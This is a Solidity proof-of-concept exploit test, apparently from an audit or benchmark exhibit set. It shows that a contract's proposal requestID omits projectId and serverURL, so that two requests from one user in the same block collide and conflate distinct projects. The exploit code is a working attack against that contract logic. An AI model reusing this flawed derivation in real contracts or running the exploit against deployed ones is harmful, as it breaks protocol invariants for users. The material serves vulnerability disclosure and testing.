// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_185_L09b1_r2 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_specific_timing", 1);

        address attacker = address(0xB0B);
        bytes32 projectA = keccak256("project-A");
        bytes32 projectB = keccak256("project-B");
        string memory recParam = "eyJ0eXBlIjoiREEiLCJsYXRlbmN5Ijo1fQ==";
        string memory urlA = "https://solver-a.example";
        string memory urlB = "https://solver-b.example";

        uint256 totalBefore = blueprint.totalProposalRequest();

        // Two legitimate proposal requests from the same user, two distinct
        // projects, two distinct serverURLs — but mined in the same block.
        vm.startPrank(attacker);
        bytes32 reqA = blueprint.createProjectIDAndProposalRequest(projectA, recParam, urlA);
        bytes32 reqB = blueprint.createProjectIDAndProposalRequest(projectB, recParam, urlB);
        vm.stopPrank();

        // Exact state delta: the protocol counted two requests...
        assertEq(blueprint.totalProposalRequest() - totalBefore, 2, "two requests were counted");

        // ...yet both distinct projects are keyed to the SAME requestID.
        // requestID = keccak(timestamp, user, base64RecParam, chainid) omits
        // projectId and serverURL, so the uniqueness invariant is broken.
        assertEq(reqA, reqB, "expected same-block requestID collision across distinct projects");

        // Both projects exist and are distinct, but share one requestProposalID:
        // the first request is silently overwritten/conflated and can never be
        // addressed independently by the backend or by requestID-keyed state.
        (, bytes32 storedA,) = blueprint.getProjectInfo(projectA);
        (, bytes32 storedB,) = blueprint.getProjectInfo(projectB);
        assertEq(storedA, reqA, "project A requestProposalID mismatch");
        assertEq(storedB, reqA, "project B requestProposalID mismatch");
        assertEq(blueprint.getLatestProposalRequestID(attacker), reqA, "latest requestID conflated");

        // The EIP-712 digest DOES bind projectId (and the user signed distinct
        // intents), proving the onchain requestID derivation is the flaw: it
        // drops projectId and serverURL that the signed message includes.
        bytes32 digestA = blueprint.getRequestProposalDigest(projectA, recParam, urlA);
        bytes32 digestB = blueprint.getRequestProposalDigest(projectB, recParam, urlB);
        assertNotEq(digestA, digestB, "signed intents are distinct, yet onchain IDs collide");

        _impact("broken_invariant", 1);
    }
}
